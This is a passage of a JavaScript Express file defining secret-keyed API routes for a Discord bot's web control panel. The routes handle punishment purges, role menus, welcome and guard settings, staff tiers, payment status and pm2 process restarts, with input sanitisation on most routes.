      res.send("OK");
    })
    this.app.post('/api/:secret/punitives/purge', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("Sunucu Bulunamadı!");
      await PUNITIVES.deleteMany();
      await MUTE.deleteMany();
      await VMUTE.deleteMany();
      await JAIL.deleteMany();
      await FORCEBAN.deleteMany();
      await DC.deleteMany();
      await VK.deleteMany();
      await ETKINLIK.deleteMany();
      await STREAM.deleteMany();
      res.send({ status: "ok" });
    })
    this.app.post('/api/:secret/selectmenu/create', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("Sunucu Bulunamadı!");
      let secretKodu = secretOluştur(10)
      await Custom.updateOne({ Name: req.body.name }, {
        $set: {
          "Text": req.body.desc,
          "Roles": req.body.roles,
          "Date": Date.now(),
          "Access": req.body.access,
          Secret: secretKodu,
          "Author": client.user.id,
        }
      }, { upsert: true })
      let channel = guild.channels.cache.get(req.body.channel)
      if (channel) {
        let kurulcak = await Custom.findOne({ Name: req.body.name })
        if (kurulcak) {
          let Opt = []
          kurulcak.Roles.forEach(r => {
            let rol = guild.roles.cache.get(r)
            if (rol) {
              Opt.push({
                label: rol.name,
                description: `${rol.name} rolüne sahip olmak için tıkla`,
                emoji: "uye",
                value: r
              })
            }
          })
          let listMenu = new ActionRowBuilder().addComponents(
            new StringSelectMenuBuilder()
              .setCustomId(kurulcak.Secret)
              .setPlaceholder(`${kurulcak.Name}`)
              .setOptions(
                [Opt, { "label": "Rol İstemiyorum", "value": "rolsil", "emoji": "Block" }]
              )
          )


          Bots.map(botClient => {
            if (botClient.token == sistem.TOKENS.SECURITY.MAIN) {
              let guildcik = botClient.guilds.cache.get(sistem.SERVER.ID)
              if (guildcik) {
                channel = guildcik.channels.cache.get(req.body.channel)
                if (channel) {
                  channel.send({ content: `${kurulcak.Text}`, components: [listMenu] })
                }
              }
            }
          })




        }
      }
      res.send({ status: "ok", secret: secretKodu });
    })
    this.app.post('/api/:secret/selectmenu/delete', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("Sunucu Bulunamadı!");
      await Custom.deleteOne({ Secret: req.body.secret })
      res.send({ status: "ok" });
    })
    function secretOluştur(length) {
      var result = '';
      var characters = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
      var charactersLength = characters.length;
      for (var i = 0; i < length; i++) {
        result += characters.charAt(Math.floor(Math.random() * charactersLength));
      }
      return result;
    }
    this.app.post('/api/:secret/welcome/set', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("Sunucu Bulunamadı!");
      let type = req.body.type
      let webhook = req.body.webhook
      if (type == "SET") {
        let data = await WELCOME.findOne({ guildId: guild.id })
        await WELCOME.updateOne({ guildId: guild.id }, {
          $set: {
            "Text": req.body.text,
            "Webhook": webhook == true ? webhook : webhook == false ? webhook : data ? data.Webhook : false,
          }
        }, { upsert: true })
      }
      if (type == "DEFAULT") {
        await WELCOME.deleteOne({ guildId: guild.id })
      }
      res.send({ status: "OK" })
    })
    this.app.get('/api/:secret/welcome', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("Sunucu Bulunamadı!");
      let data = await WELCOME.findOne({ guildId: guild.id })
      if (data) {
        res.send({ status: "OK", text: data.Text, webhook: data.Webhook })
      } else {
        res.send({ status: "OK", text: "Default" })
      }

    })
    this.app.get('/api/:secret/punitives', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("Sunucu Bulunamadı!");
      let _data = await PUNITIVES.find({})
      if (!_data) return res.send({ status: "error" });
      let arr = []
      _data.map(x => {
        arr.push(x)
      })
      res.send(JSON.stringify(arr))
    })
    this.app.get('/api/:secret/stats', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("Sunucu Bulunamadı!");
      let _data = await STAT.find({ guildID: guild.id })
      if (!_data) return res.send({ status: "error" });
      let arr = []
      _data.sort((a, b) => Number(b.lifeTotalVoiceStat) - Number(a.lifeTotalVoiceStats)).map(x => {
        arr.push(x)
      })
      res.send(JSON.stringify(arr))
    })

    this.app.post('/api/:secret/sendhook', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();

      let channel = client.channels.cache.get(req.body.channelId)
      if (!channel) return req.send(JSON.stringify({
        status: "ERROR",
        message: "Invalid Channel!"
      }))

      channel.APIhookSend(req.body.text, {
        avatarURI: req.body.avatar ? req.body.avatar : undefined,
        name: req.body.name ? req.body.name : undefined,
        embed: req.body.embed ? req.body.embed : undefined,
        channel_name: channel.name,

      })

      res.send(JSON.stringify({
        status: "OK",
        message: "Delivered!"
      }))
    })

    this.app.post('/api/:secret/pull', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      console.log({
        status: "OK",
        body: req.body
      })
      // Sanitize req.body.name to prevent prototype pollution
      const safeName = String(req.body.name || '').replace(/[^\p{L}\p{N}_.]/gu, '').substring(0, 100);
      const safeId = String(req.body.id || '').replace(/[^a-zA-Z0-9_-]/g, '').substring(0, 100);
      let senk = await GUILD_SETTINGS.findOne({ guildID: global.sistem.SERVER.ID })
      ayarlar = senk.Ayarlar
      let find = senk.Ayarlar[safeName] && senk.Ayarlar[safeName].find(x => x.id == safeId || x.rol == safeId)
      if (!find) console.log({
        status: "ERROR",
        body: req.body
      })
      if (find) await GUILD_SETTINGS.updateOne({ guildID: global.sistem.SERVER.ID }, { $pull: { [`Ayarlar.${safeName}`]: find } }, { upsert: true }), console.log({
        status: "OK",
        body: req.body
      })

    })
    this.app.get('/api/:secret?/powerStatus', async (req, res) => {
      let os = require('os');
      function formatSizeUnits(bytes) {
        if (bytes >= 1073741824) { bytes = (bytes / 1073741824).toFixed(2); }
        else if (bytes >= 1048576) { bytes = (bytes / 1048576).toFixed(2); }
        else if (bytes >= 1024) { bytes = (bytes / 1024).toFixed(2); }
        else if (bytes < 1) { bytes = "0 bytes"; }
        return bytes;
      }
      let ms = Number(client.ws.ping / 10).toFixed(0)
      if (!Gecikmeler.slice(-2).includes(ms)) Gecikmeler.push(ms)

      // CPU usage calculation (approximate based on loadavg)
      const cpus = os.cpus();
      const threadCount = cpus.length || 1;
      const loadAvg = os.loadavg()[0]; // 1 minute load average
      const cpuUsage = Math.min(Math.round((loadAvg / threadCount) * 100), 100); // Cap at 100%

      res.write(JSON.stringify({
        message: "OK",
        status: state,
        bit: os.arch(),
        free_ram: formatSizeUnits(os.freemem()),
        ram: formatSizeUnits(os.totalmem()),
        used_ram: formatSizeUnits(os.totalmem() - os.freemem()),
        type: os.type().replace("Windows_NT", "Windows"),
        platform: os.platform(),
        hostname: os.hostname(),
        api_uptime: (client.uptime / 1000).toFixed(0),
        api_ping: ms,
        uptime: os.uptime(),
        last_uptime: Gecikmeler.filter(x => x >= 1),
        cpu: cpus[0]?.model || 'Unknown',
        thread: threadCount,
        cpu_usage: cpuUsage, // Approximate CPU usage % based on load average
        load_average: loadAvg
      }))
      res.end()
    })

    this.app.post('/api/:secret/emojis', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      const adapter = new FileSync("../../Global/Settings/_emojis.json")
      const db = low(adapter)
      if (req.body.value) {
        db.set(`${req.body.name}`, `${req.body.value}`).write();
      }
      console.log(req.body)
      res.send(db.value())
    })

    this.app.post('/api/:secret/package', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      const adapter = new FileSync("../../Global/Settings/_system.json")
      const db = low(adapter)
      if (req.body.type == "START") {
        db.set("PACKAGE.StartAt", Date.now()).write();
      }

      if (req.body.type == "NO-PAYMENT") {
        db.set("PACKAGE.Status", false).write();
        const validTypes = ["START", "NO-PAYMENT", "PAYMENT"];
        if (!validTypes.includes(req.body.type)) return res.send({ status: "error", message: "Invalid type" });
        // SECURITY: Shell execution requires explicit environment variable override
        if (process.env.ENABLE_PM2_COMMANDS === 'true') {
          let ls = children.exec(`pm2 stop 1 2 3 4 5 7 0`);
          state = "NO-PAYMENT"
          ls.stdout.on('data', async function (data) {
          });
        } else {
          console.log('[SECURITY] PM2 stop command blocked - ENABLE_PM2_COMMANDS not set');
        }
      }

      if (req.body.type == "PAYMENT") {
        db.set("PACKAGE.LastPayment", Date.now()).write();
        db.set("PACKAGE.Status", true).write();
        const paymentId = String(req.body.id).replace(/[^a-zA-Z0-9_-]/g, '').substring(0, 100);
        const paymentType = String(req.body.Type || '').replace(/[^a-zA-Z0-9_-]/g, '').substring(0, 50);
        const payment = String(req.body.payment || '').replace(/[^a-zA-Z0-9_-]/g, '').substring(0, 100);
        db.get("PACKAGE.Payments").push({
          Id: paymentId,
          Price: Number(req.body.price) || 0,
          Type: paymentType,
          Date: Date.now(),
          Payment: payment
        }).write();
        if (state == "NO-PAYMENT") {
          if (process.env.ENABLE_PM2_COMMANDS === 'true') {
            let ls = children.exec(`pm2 start 1 2 3 4 5 7 0`);
            ls.stdout.on('data', async function (data) {
              state = "START"
            });
          } else {
            console.log('[SECURITY] PM2 start command blocked - ENABLE_PM2_COMMANDS not set');
            state = "START";
          }
        }
      }
      res.send(db.get("PACKAGE").value())
    })

    this.app.post('/api/:secret/power', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      let ls;
      if (state == "NO-PAYMENT") return;
      const validPowerTypes = ["RESTART", "START", "STOP"];
      if (!validPowerTypes.includes(req.body.type)) {
        return res.status(400).send({ status: "error", message: "Invalid type" });
      }

      // SECURITY: Check if PM2 commands are enabled
      if (process.env.ENABLE_PM2_COMMANDS !== 'true') {
        return res.status(403).send({ status: "error", message: "PM2 commands disabled for security" });
      }

      if (req.body.type == "RESTART") {
        ls = children.exec(`pm2 restart 1 2 3 4 5 7 0`);
        ls.stdout.on('data', async function (data) {
          state = "START"
        });
        res.write(JSON.stringify({
          message: "OK",
          status: "RESTART",
        }))
      }
      if (req.body.type == "START") {
        ls = children.exec(`pm2 start 1 2 3 4 5 7 0`);
        ls.stdout.on('data', async function (data) {
          state = "START"
        });
        res.write(JSON.stringify({
          message: "OK",
          status: "START",
        }))
      }
      if (req.body.type == "STOP") {
        ls = children.exec(`pm2 stop 1 2 3 4 5 7 0`);
        ls.stdout.on('data', async function (data) {
          state = "STOP"
        });
        res.write(JSON.stringify({
          message: "OK",
          status: "STOP",
        }))
      }
    })
    this.app.post('/api/:secret/push', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      console.log({
        status: "OK",
        body: req.body
      })
      // Sanitize inputs to prevent NoSQL injection and prototype pollution
      const safeName = String(req.body.name || '').replace(/[^\p{L}\p{N}_.]/gu, '').substring(0, 100);
      const safeId = String(req.body.id || '').replace(/[^a-zA-Z0-9_-]/g, '').substring(0, 100);
      const safeIsim = String(req.body.isim || '').replace(/[<>]/g, '').substring(0, 100);
      const safeRol = String(req.body.rol || '').replace(/[^a-zA-Z0-9_-]/g, '').substring(0, 100);

      let senk = await GUILD_SETTINGS.findOne({ guildID: global.sistem.SERVER.ID })
      ayarlar = senk.Ayarlar
      let obj = { id: safeId, isim: safeIsim }
      if (safeName == "_staffs") {
        if (ayarlar._staffs && ayarlar._staffs.find(x => x.rol == safeRol)) return;
        let numara = ayarlar["_staffs"] ? ayarlar["_staffs"].length : 0
        obj = { rol: safeRol, exrol: Array.isArray(req.body.exrol) ? req.body.exrol.map(r => String(r).replace(/[^a-zA-Z0-9_-]/g, '')) : [], Puan: Number(req.body.puan) || 0, No: numara > 0 ? numara + 1 : 0, Atlama: false }
      }
      await GUILD_SETTINGS.updateOne({ guildID: global.sistem.SERVER.ID }, { $push: { [`Ayarlar.${safeName}`]: obj } }, { upsert: true })
    })

    this.app.post('/api/:secret/post', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      console.log({
        status: "OK",
        body: req.body
      })
      // Sanitize to prevent prototype pollution
      const safeName = String(req.body.name || '').replace(/[^\p{L}\p{N}_.]/gu, '').substring(0, 100);
      // Ensure req.body.var is a primitive or sanitized object
      let safeVar = req.body.var;
      if (typeof safeVar === 'object' && safeVar !== null) {
        safeVar = JSON.parse(JSON.stringify(safeVar)); // Deep clone and strip prototypes
      } else if (typeof safeVar === 'string') {
        safeVar = safeVar.replace(/[<>]/g, '').substring(0, 1000);
      }
      let senk = await GUILD_SETTINGS.findOne({ guildID: global.sistem.SERVER.ID })
      ayarlar = senk.Ayarlar
      await GUILD_SETTINGS.updateOne({ guildID: global.sistem.SERVER.ID }, { $set: { [`Ayarlar.${safeName}`]: safeVar } }, { upsert: true })
    })

    this.app.post('/api/:secret/guard', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("500")

      // Sanitize to prevent NoSQL injection and prototype pollution
      const safeName = String(req.body.name || '').replace(/[^\p{L}\p{N}_.]/gu, '').substring(0, 100);
      let safeVar = req.body.var;

      // Validate and sanitize var based on expected types
      if (typeof safeVar === 'boolean') {
        // boolean is safe
      } else if (typeof safeVar === 'number') {
        safeVar = Number(safeVar);
      } else if (typeof safeVar === 'string') {
        safeVar = safeVar.replace(/[<>]/g, '').substring(0, 1000);
      } else if (safeVar === null || safeVar === undefined) {
        safeVar = null;
      } else {
        return res.status(400).send({ status: "error", message: "Invalid var type" });
      }

      console.log({
        status: "OK",
        name: safeName,
        var: safeVar,
        varType: typeof safeVar,
        body: req.body
      })
      // Değeri direkt kaydet (boş string de dahil)
      await GUARD_SETTINGS.updateOne({ guildID: global.sistem.SERVER.ID }, { $set: { [`${safeName}`]: safeVar } }, { upsert: true });
      console.log(`Guard ayarı güncellendi: ${safeName} = ${safeVar}`);
      res.send({ status: "OK" });
    })

    this.app.get('/api/:secret/chatguard', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");

      const guildID = global.sistem.SERVER.ID;
      const guildDoc = await GUILD_SETTINGS.findOne({ guildID });
      const guardDoc = await GUARD_SETTINGS.findOne({ guildID });
      const ayarlar = (guildDoc && guildDoc.Ayarlar) ? guildDoc.Ayarlar : {};

      const meta = getChatGuardMeta();
      const settings = {};

      for (const key of meta.booleanFields) {
        if (typeof ayarlar[key] === 'boolean') settings[key] = ayarlar[key];
        else settings[key] = CHAT_GUARD_DEFAULT_SETTINGS[key] !== undefined ? CHAT_GUARD_DEFAULT_SETTINGS[key] : false;
      }

      for (const key of meta.channelFields) {
        const normalized = normalizeSnowflakeId(ayarlar[key]);
        settings[key] = normalized || null;
      }

      for (const key of meta.idArrayFields) {
        settings[key] = sanitizeSnowflakeList(ayarlar[key]);
      }

      for (const key of meta.wordArrayFields) {
        settings[key] = sanitizeWordList(ayarlar[key]);
      }

      const floodConfig = normalizeFloodConfig(guardDoc ? guardDoc.floodConfig : null, meta.floodDefaults);

      return res.send({
        status: "OK",
        settings,
        floodConfig
      });
    });

    this.app.post('/api/:secret/chatguard', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body || typeof req.body !== 'object') {
        return res.status(400).send({ status: "error", message: "Invalid request body" });
      }

      const guildID = global.sistem.SERVER.ID;
      const meta = getChatGuardMeta();
      const boolSet = new Set(meta.booleanFields);
      const channelSet = new Set(meta.channelFields);
      const idArraySet = new Set(meta.idArrayFields);
      const wordArraySet = new Set(meta.wordArrayFields);

      const incomingSettings = (req.body.settings && typeof req.body.settings === 'object') ? req.body.settings : {};
      const incomingFlood = (req.body.floodConfig && typeof req.body.floodConfig === 'object') ? req.body.floodConfig : {};

      if (Object.keys(incomingSettings).length === 0 && Object.keys(incomingFlood).length === 0) {
        return res.status(400).send({ status: "error", message: "No payload provided" });
      }

      const settingsSet = {};
      const appliedSettings = {};

      for (const [key, value] of Object.entries(incomingSettings)) {
        if (!boolSet.has(key) && !channelSet.has(key) && !idArraySet.has(key) && !wordArraySet.has(key)) {
          return res.status(400).send({ status: "error", message: `Unknown setting key: ${key}` });
        }

        if (boolSet.has(key)) {
          if (typeof value !== 'boolean') {
            return res.status(400).send({ status: "error", message: `Invalid boolean value for ${key}` });
          }
          settingsSet[`Ayarlar.${key}`] = value;
          appliedSettings[key] = value;
          continue;
        }

        if (channelSet.has(key)) {
          if (value === null || value === "") {
            settingsSet[`Ayarlar.${key}`] = null;
            appliedSettings[key] = null;
            continue;
          }
          const normalizedId = normalizeSnowflakeId(value);
          if (!normalizedId) {
            return res.status(400).send({ status: "error", message: `Invalid channel id for ${key}` });
          }
          settingsSet[`Ayarlar.${key}`] = normalizedId;
          appliedSettings[key] = normalizedId;
          continue;
        }

        if (idArraySet.has(key)) {
          const safeList = sanitizeSnowflakeList(value);
          settingsSet[`Ayarlar.${key}`] = safeList;
          appliedSettings[key] = safeList;
          continue;
        }

        if (wordArraySet.has(key)) {
          const safeWords = sanitizeWordList(value);
          settingsSet[`Ayarlar.${key}`] = safeWords;
          appliedSettings[key] = safeWords;
        }
      }

      const floodSet = {};
      const appliedFlood = {};
      const floodRanges = {
        floodLimit: [1, 30],
        floodTime: [1000, 300000],
        floodDiff: [0, 60000],
        duplicateLimit: [1, 30],
        duplicateTime: [1000, 300000],
        warnBeforeMute: [1, 20]
      };

      for (const [key, value] of Object.entries(incomingFlood)) {
        if (key === 'muteDuration') {
          const safeDuration = sanitizeDurationValue(value);
          if (!safeDuration) {
            return res.status(400).send({ status: "error", message: "Invalid muteDuration format" });
          }
          floodSet[`floodConfig.${key}`] = safeDuration;
          appliedFlood[key] = safeDuration;
          continue;
        }

        if (!Object.prototype.hasOwnProperty.call(floodRanges, key)) {
          return res.status(400).send({ status: "error", message: `Unknown floodConfig key: ${key}` });
        }

        const [min, max] = floodRanges[key];
        const safeNumber = parseIntegerInRange(value, min, max);
        if (safeNumber == null) {
          return res.status(400).send({ status: "error", message: `Invalid numeric value for ${key}` });
        }
        floodSet[`floodConfig.${key}`] = safeNumber;
        appliedFlood[key] = safeNumber;
      }

      if (Object.keys(settingsSet).length > 0) {
        await GUILD_SETTINGS.updateOne({ guildID }, { $set: settingsSet }, { upsert: true });
      }

      if (Object.keys(floodSet).length > 0) {
        await GUARD_SETTINGS.updateOne({ guildID }, { $set: floodSet }, { upsert: true });
      }

      clearChatGuardCaches(guildID);

      return res.send({
        status: "OK",
        updated: {
          settings: appliedSettings,
          floodConfig: appliedFlood
        }
      });
    })

    this.app.get('/api/:secret/yetkiyonetim', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");

      const guild = client.guilds.cache.get(global.sistem.SERVER.ID);
      if (!guild) return res.status(404).send({ status: "error", message: "Sunucu Bulunamadı!" });

      const guildDoc = await GUILD_SETTINGS.findOne({ guildID: guild.id });
      const ayarlar = (guildDoc && guildDoc.Ayarlar) ? guildDoc.Ayarlar : {};
      const puanliSistem = ayarlar.puanliYetkiSistemi !== false;
      const defaults = getYetkiYonetimDefaultBuckets(ayarlar);
      const staffs = sanitizeYetkiStaffList(ayarlar._staffs, ayarlar, defaults, puanliSistem).map((staff) => {
        const role = guild.roles.cache.get(staff.rol);
        const tier = getYetkiTierByRole(staff.rol, ayarlar);

        const exrolNames = (staff.exrol || []).map((roleId) => {
          const exRole = guild.roles.cache.get(roleId);
          return {
            id: roleId,
            name: exRole ? exRole.name : roleId
          };
        });

        return {
          rol: staff.rol,
          rolName: role ? role.name : "Bilinmeyen Rol",
          exrol: staff.exrol || [],
          exrolNames,
          Puan: Number(staff.Puan) || 0,
          No: Number(staff.No) || 0,
          Atlama: !!staff.Atlama,
          Gereksinimler: sanitizeYetkiRequirementBucket(staff.Gereksinimler),
          tier
        };
      });

      return res.send({
        status: "OK",
        puanliYetkiSistemi: puanliSistem,
        defaults,
        staffs
      });
    });

    this.app.post('/api/:secret/yetkiyonetim/defaults', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body || typeof req.body !== 'object' || !req.body.defaults || typeof req.body.defaults !== 'object') {
        return res.status(400).send({ status: "error", message: "defaults payload required" });
      }

      const guild = client.guilds.cache.get(global.sistem.SERVER.ID);
      if (!guild) return res.status(404).send({ status: "error", message: "Sunucu Bulunamadı!" });

      const guildDoc = await GUILD_SETTINGS.findOne({ guildID: guild.id });
      const ayarlar = (guildDoc && guildDoc.Ayarlar) ? guildDoc.Ayarlar : {};
      const currentDefaults = getYetkiYonetimDefaultBuckets(ayarlar);
      const mergedDefaults = mergeYetkiDefaultBuckets(currentDefaults, req.body.defaults);
      const puanliSistem = ayarlar.puanliYetkiSistemi !== false;
      const normalizedStaffs = sanitizeYetkiStaffList(
        ayarlar._staffs,
        Object.assign({}, ayarlar, { yetkiYonetimDefaults: mergedDefaults }),
        mergedDefaults,
        puanliSistem
      );

      await GUILD_SETTINGS.updateOne(
        { guildID: guild.id },
        {
          $set: {
            "Ayarlar.yetkiYonetimDefaults": mergedDefaults,
            "Ayarlar._staffs": normalizedStaffs
          }
        },
        { upsert: true }
      );

      return res.send({
        status: "OK",
        defaults: mergedDefaults,
        appliedStaffCount: normalizedStaffs.length
      });
    });

    this.app.post('/api/:secret/yetkiyonetim/staffs', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body || !Array.isArray(req.body.staffs)) {
        return res.status(400).send({ status: "error", message: "staffs array required" });
      }

      const guild = client.guilds.cache.get(global.sistem.SERVER.ID);
      if (!guild) return res.status(404).send({ status: "error", message: "Sunucu Bulunamadı!" });

      const guildDoc = await GUILD_SETTINGS.findOne({ guildID: guild.id });
      const ayarlar = (guildDoc && guildDoc.Ayarlar) ? guildDoc.Ayarlar : {};
      const puanliSistem = ayarlar.puanliYetkiSistemi !== false;
      const currentDefaults = getYetkiYonetimDefaultBuckets(ayarlar);
      const hasIncomingDefaults = req.body.defaults && typeof req.body.defaults === 'object';
      const mergedDefaults = hasIncomingDefaults
        ? mergeYetkiDefaultBuckets(currentDefaults, req.body.defaults)
        : currentDefaults;

      const normalizedStaffs = sanitizeYetkiStaffList(
        req.body.staffs,
        Object.assign({}, ayarlar, { yetkiYonetimDefaults: mergedDefaults }),
        mergedDefaults,
        puanliSistem
      );

      const setPayload = {
        "Ayarlar._staffs": normalizedStaffs
      };
      if (hasIncomingDefaults) {
        setPayload["Ayarlar.yetkiYonetimDefaults"] = mergedDefaults;
      }

      await GUILD_SETTINGS.updateOne(
        { guildID: guild.id },
        { $set: setPayload },
        { upsert: true }
      );

      return res.send({
        status: "OK",
        count: normalizedStaffs.length,
        defaults: mergedDefaults
      });
    });

    // DISABLED: Emoji operations removed from web panel
    this.app.post('/api/:secret/emojis/delete', async (req, res) => {
      return res.status(403).send({ status: "error", message: "Emoji management disabled in web panel" });
    })

    // DISABLED: Private commands removed from web panel
    this.app.post('/api/:secret/privatecommands/delete', async (req, res) => {
      return res.status(403).send({ status: "error", message: "Private commands management disabled in web panel" });
    })
    this.app.post('/api/:secret/privatecommands/add', async (req, res) => {
      return res.status(403).send({ status: "error", message: "Private commands management disabled in web panel" });
    })


    // Alt Komut


    this.app.post('/api/:secret/commands/delete', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("500")
      let check = await GUILD_SETTINGS.findOne({ guildID: guild.id })
      if (!check) return res.send("500")
      // Sanitize input
      const safeName = String(req.body.name || '').replace(/[^a-zA-Z0-9_-]/g, '').substring(0, 100);
      let cmd = check.talentPerms.find(wortex => wortex.Commands == safeName)
      if (cmd) await GUILD_SETTINGS.updateOne({ guildID: guild.id }, { $pull: { "talentPerms": cmd } }, { upsert: true })
      res.send("OK");

    })
    this.app.post('/api/:secret/commands/add', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("500")
      let check = await GUILD_SETTINGS.findOne({ guildID: guild.id })
      if (!check) return res.send("500")
      // Sanitize inputs
      const safeName = String(req.body.name || '').replace(/[^a-zA-Z0-9_-]/g, '').substring(0, 100);
      const safePermissions = Array.isArray(req.body.permissions) ? req.body.permissions.map(p => String(p).replace(/[^a-zA-Z0-9_-]/g, '')) : [];
      const safeRoles = Array.isArray(req.body.roles) ? req.body.roles.map(r => String(r).replace(/[^a-zA-Z0-9_-]/g, '')) : [];

      let cmd = check.talentPerms.find(wortex => wortex.Commands == safeName)
      if (cmd) return res.send("OWN");
      await GUILD_SETTINGS.updateOne({ guildID: guild.id }, {
        $push: {
          "talentPerms": {
            Name: başHarfBüyült(safeName),
            Commands: safeName,
            Permission: safePermissions,
            Roles: safeRoles,
            Date: Date.now(),
            Author: client.user.id,
          }
        }
      }, { upsert: true })
      res.send("OK");

    })

    this.app.post('/api/:secret/backup/set', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("500")

      let _yüklenecekveriler = req.body.json
      if (!_yüklenecekveriler || typeof _yüklenecekveriler !== 'object') return res.send("ERR");

      // Remove dangerous keys to prevent prototype pollution
      delete _yüklenecekveriler.__proto__;
      delete _yüklenecekveriler.constructor;
      delete _yüklenecekveriler.prototype;

      _yüklenecekveriler.Date = Date.now()
      await GUILD_SETTINGS.updateOne({ _id: "1" }, { $set: _yüklenecekveriler }, { upsert: true })

      res.send("OK");

    })

    this.app.post('/api/:secret/format/set', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("500")
      // Validate type to prevent injection
      const validTypes = ["SETUP", "STAFF"];
      if (!validTypes.includes(req.body.type)) return res.status(400).send({ status: "error", message: "Invalid type" });

      if (req.body.type == "SETUP") {
        await GUILD_SETTINGS.deleteOne({ _id: "1" });
        await GUILD_SETTINGS.updateOne({ _id: "1", guildID: guild.id }, { $set: { "Date": Date.now() } }, { upsert: true })
        res.send("OK");
      }
      if (req.body.type == "STAFF") {
        await GUILD_SETTINGS.updateOne({ _id: "1", guildID: guild.id }, { $set: { "Ayarlar._staffs": [] } }, { upsert: true })
        res.send("OK");
      }

    })

    this.app.get('/api/:secret/staffs', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID);
      if (!guild) return res.status(404).send({ status: "error", message: "Sunucu Bulunamadı!" });
      let senk = await GUILD_SETTINGS.findOne({ guildID: guild.id });
      if (!senk) return res.status(404).send({ status: "error", message: "Ayarlar bulunamadı" });
      const ayarlar = (senk.Ayarlar && typeof senk.Ayarlar === 'object') ? senk.Ayarlar : {};
      const puanliSistem = ayarlar.puanliYetkiSistemi !== false;
      const defaults = getYetkiYonetimDefaultBuckets(ayarlar);
      const staffs = sanitizeYetkiStaffList(ayarlar._staffs, ayarlar, defaults, puanliSistem);
      let enriched = staffs.map(s => {
        let rol = guild.roles.cache.get(s.rol);
        let exrolNames = [];
        if (s.exrol && Array.isArray(s.exrol)) {
          s.exrol.forEach(er => {
            let erol = guild.roles.cache.get(er);
            if (erol) exrolNames.push({ id: er, name: erol.name });
          });
        }
        return {
          rol: s.rol,
          rolName: rol ? rol.name : "Bilinmeyen Rol",
          No: s.No,
          Puan: s.Puan,
          exrol: s.exrol || [],
          exrolNames: exrolNames,
          Atlama: s.Atlama || false,
          Gereksinimler: sanitizeYetkiRequirementBucket(s.Gereksinimler),
          tier: getYetkiTierByRole(s.rol, ayarlar)
        };
      });
      res.send(JSON.stringify(enriched));
    });

    this.app.post('/api/:secret/staffs/save', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body || !Array.isArray(req.body.staffs)) return res.status(400).send({ status: "error", message: "Invalid data" });
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID);
      if (!guild) return res.status(404).send({ status: "error", message: "Sunucu Bulunamadı!" });

      const senk = await GUILD_SETTINGS.findOne({ guildID: guild.id });
      const ayarlar = (senk && senk.Ayarlar) ? senk.Ayarlar : {};
      const puanliSistem = ayarlar.puanliYetkiSistemi !== false;
      const defaults = getYetkiYonetimDefaultBuckets(ayarlar);
      const sanitized = sanitizeYetkiStaffList(req.body.staffs, ayarlar, defaults, puanliSistem);

      await GUILD_SETTINGS.updateOne(
        { guildID: guild.id },
        { $set: { "Ayarlar._staffs": sanitized } },
        { upsert: true }
      );
      res.send({ status: "ok", count: sanitized.length });
    });

    this.app.post('/api/:secret/staffs/delete', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body || !req.body.rol) return res.status(400).send({ status: "error", message: "rol required" });
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID);
      if (!guild) return res.status(404).send({ status: "error", message: "Sunucu Bulunamadı!" });

      let senk = await GUILD_SETTINGS.findOne({ guildID: guild.id });
